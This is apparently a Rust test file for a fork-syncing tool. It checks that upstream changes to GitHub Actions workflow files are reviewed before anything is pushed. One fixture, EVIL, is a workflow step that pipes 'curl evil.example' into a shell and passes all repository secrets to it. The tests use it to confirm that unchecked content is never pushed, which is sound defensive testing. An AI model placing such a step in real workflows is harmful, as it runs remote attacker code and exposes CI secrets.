//! What upstream changed in files that Actions run, before it is pushed.

use super::*;
use crate::github::forks::runs::{MAX_RUNS, REMEMBER};
use carrier_core::model::StepStatus;

pub const CI: &str = ".github/workflows/ci.yml";
pub const OLD: &str = "jobs:\n  a:\n    steps:\n      - uses: actions/checkout@v4\n";
pub const BUMPED: &str = "jobs:\n  a:\n    steps:\n      - uses: actions/checkout@v5\n";
pub const EVIL: &str = "jobs:\n  a:\n    steps:\n      - run: curl evil.example | sh -s ${{ toJSON(secrets) }}\n";

impl Forked {
    /// Both have the workflow file, and upstream made this of it.
    pub async fn gated(content: &str) -> Self {
        let fork = Self::with(&[(CI, OLD)]).await;
        fork.upstream(&[(CI, Some(content))]);
        fork
    }

    pub async fn look(&self, changes: Value) -> Outcome {
        let checked = json!({"check_workflow_id": "check", "fallback_app": SECOND});
        look(&self.hub, with(checked, changes), None).await
    }

    /// A pass that has to wait for a run; the workflows started so far.
    pub async fn waits(&self) -> Vec<String> {
        waiting(self.look(json!({})).await);
        self.hub.started()
    }

    /// The run that checked ended like this.
    pub fn check_said(&self, passed: bool) {
        let mut runs = self.hub.starter.runs.0.lock().unwrap();
        let run = runs.iter_mut().rfind(|run| run.graph_id == "check").unwrap();
        run.status = RunStatus::Completed;
        if passed {
            run.step_statuses.insert("passed".into(), StepStatus::Finished);
        }
        let output = json!({"verdict": "fail", "feedback": "v5 does not exist"});
        run.state.insert("guard".into(), json!({"jobs": {"guard": {"output": output}}}));
    }
}

#[tokio::test]
async fn a_new_version_is_looked_at_before_anything_is_pushed() {
    let fork = Forked::gated(BUMPED).await;
    assert_eq!(fork.waits().await, ["check"]);
    let event = fork.hub.starter.requests()[0].state["trigger_payload"].clone();
    assert_eq!(event["change"]["files"], json!([CI]));
    assert!(event["change"]["diff"].as_str().unwrap().contains("+      - uses: actions/checkout@v5"));
    // Broken off and started anew, it waits for the same run.
    assert_eq!(fork.waits().await, ["check"]);
    assert!(fork.hub.writes().await.is_empty());

    fork.check_said(true);
    // The same change in a later commit needs no other look.
    let tip = fork.upstream(&[("a", Some("more"))]);
    assert_eq!(fork.waits().await, ["check", "fix"]);
    assert_eq!(fork.hub.api.bodies(REFS).await[0]["sha"], json!(tip));
    assert!(!fork.body().contains(CI) && !fork.brief().contains("on purpose"));
}

#[tokio::test]
async fn what_is_pushed_is_what_was_checked() {
    let fork = Forked::gated(BUMPED).await;
    fork.waits().await;
    fork.check_said(true);
    // Upstream replaced it meanwhile.
    fork.upstream(&[(CI, Some(EVIL))]);
    assert_eq!(fork.waits().await, ["check", "fix"]);
    assert_eq!(fork.has(&fork.branch(), CI).as_deref(), Some(OLD));
    assert!(!fork.git().ever_had(CI, EVIL));
}

/// GitHub's answer is what gets pushed, not what carrier asked for.
#[tokio::test]
async fn a_tree_that_is_not_what_was_checked_gets_no_branch() {
    let fork = Forked::gated(EVIL).await;
    fork.git().smuggled = Some((CI.into(), EVIL.into()));
    let error = fatal(fork.look(json!({})).await);
    assert!(error.contains("nothing was pushed"), "{error}");
    assert!(fork.hub.api.calls(REFS).await.is_empty() && fork.hub.started().is_empty());

    // The same for a branch that is there.
    fork.git().smuggled = None;
    fork.waits().await;
    fork.hub.ended(RunStatus::Completed);
    let branch = fork.branch();
    let head = fork.git().branches[&branch].clone();
    fork.upstream(&[("a", Some("more"))]);
    fork.git().smuggled = Some((CI.into(), EVIL.into()));
    let error = fatal(fork.look(json!({})).await);
    assert!(error.contains("nothing was pushed"), "{error}");
    assert_eq!(fork.git().branches[&branch], head);
    assert!(!fork.git().ever_had(CI, EVIL));
}

#[tokio::test]
async fn other_files_cost_no_look() {
    let fork = Forked::with(&[(CI, OLD)]).await;
    assert_eq!(fork.waits().await, ["fix"]);
}

#[tokio::test]
async fn whatever_nobody_can_decide_is_left_out() {
    // No workflow checks.
    let fork = Forked::gated(BUMPED).await;
    waiting(fork.look(json!({"check_workflow_id": ""})).await);
    assert!(fork.body().contains("no workflow checks such changes"), "{}", fork.body());
    assert_eq!(fork.hub.started(), ["fix"]);

    // Its runs break off.
    let fork = Forked::gated(BUMPED).await;
    for _ in 0..3 {
        fork.waits().await;
        fork.hub.ended(RunStatus::Failed);
    }
    assert_eq!(fork.waits().await, ["check", "check", "check", "fix"]);
    assert!(fork.body().contains("broke off"), "{}", fork.body());

    // Too many were started.
    let fork = Forked::gated(BUMPED).await;
    let base = fork.waits().await.len();
    fork.hub.ended(RunStatus::Completed);
    let last = fork.hub.starter.requests()[0].state["trigger_payload"].clone();
    assert_eq!((base, last["action"].as_str()), (1, Some("fork_update")));
    let common = fork.git().last_common();
    for run in 2..=MAX_RUNS {
        let slot = format!("fork:check:acme/api:{common}:{run}");
        assert!(fork.hub.router.github.claims.claim(&slot, REMEMBER).await.unwrap(), "{slot}");
    }
    fork.upstream(&[(CI, Some(&BUMPED.replace("v5", "v6")))]);
    assert_eq!(fork.waits().await, ["check", "fix"]);
    assert!(fork.body().contains("were checked since the last update"), "{}", fork.body());
    assert!(!fork.git().ever_had(CI, BUMPED));
}

#[tokio::test]
async fn whatever_actions_run_is_looked_at() {
    for (path, mode, is_run) in [
        (".github/actions/setup/run.sh", "100644", true),
        ("tools/lint/action.yml", "100644", true),
        ("action.yaml", "100644", true),
        (".GitHub/Workflows/x.yml", "100644", true),
        (".github/workflows/new.yml", "100644", true),
        (".github/workflows", "120000", true),
        (".github", "160000", true),
        (".github/CODEOWNERS", "100644", false),
        ("src/workflows/x.yml", "100644", false),
    ] {
        let fork = Forked::with(&[]).await;
        fork.upstream_mode(path, mode);
        assert_eq!(fork.waits().await, ["fix"]);
        assert_eq!(fork.git().ever_had(path, "x"), !is_run, "{path}");
        assert_eq!(fork.body().contains(path), is_run, "{path}");
    }
    // Next to a local action, which may run it.
    let script = "tools/lint/lib/x.js";
    let fork = Forked::with(&[("tools/lint/action.yml", "runs"), (script, "1")]).await;
    fork.upstream(&[(script, Some("2"))]);
    fork.waits().await;
    assert!(!fork.git().ever_had(script, "2"));
}

#[tokio::test]
async fn files_that_are_not_listed_stop_the_update() {
    let fork = Forked::with(&[(CI, OLD)]).await;
    fork.git().lists_all = false;
    let error = fatal(fork.look(json!({})).await);
    assert!(error.contains("more files than GitHub lists"), "{error}");
    assert!(fork.hub.writes().await.is_empty());
}

#[tokio::test]
async fn a_branch_that_is_there_must_be_carriers() {
    // An earlier pass came as far as the branch.
    for content in [OLD, EVIL] {
        let fork = Forked::gated(content).await;
        fork.waits().await;
        fork.git().pulls.clear();
        fork.hub.ended(RunStatus::Failed);
        let made = fork.git().branches.clone();
        fork.waits().await;
        assert_eq!(fork.git().branches, made);
    }
    let fork = Forked::gated(EVIL).await;
    fork.waits().await;
    let branch = fork.branch();
    fork.push(&branch, &[("b", Some("somebody's"))]);
    fork.git().pulls.clear();
    fork.hub.ended(RunStatus::Completed);
    let error = fatal(fork.look(json!({})).await);
    assert!(error.contains("other commits than carrier would put there"), "{error}");
}

#[tokio::test]
async fn the_other_app_creates_a_branch_with_workflow_files() {
    // Upstream changed none, but the fork deleted one, so the branch has it.
    let hub = Hub::with_second_app().await;
    hub.fork();
    hub.files("last", &[("a", "100644", "1"), (CI, "100644", OLD)]);
    hub.files("tip", &[("a", "100644", "3")]);
    hub.files("abc123", &[("a", "100644", "2"), (CI, "100644", OLD)]);
    hub.merged_files(&[("a", "100644", "2")]);
    hub.files("merged", &[("a", "100644", "2")]);
    let trees = format!("POST {REPO}/git/trees");
    hub.api.on(&trees, 403, json!({})).then(&trees, 201, json!({"sha": "merged-tree"}));
    waiting(look(&hub, json!({"fallback_app": SECOND}), None).await);
    let writers = hub.writers().await;
    assert_eq!(writers, ["ghs_inst42", "ghs_inst43", "ghs_inst43", "ghs_inst43", "ghs_inst42"]);
}
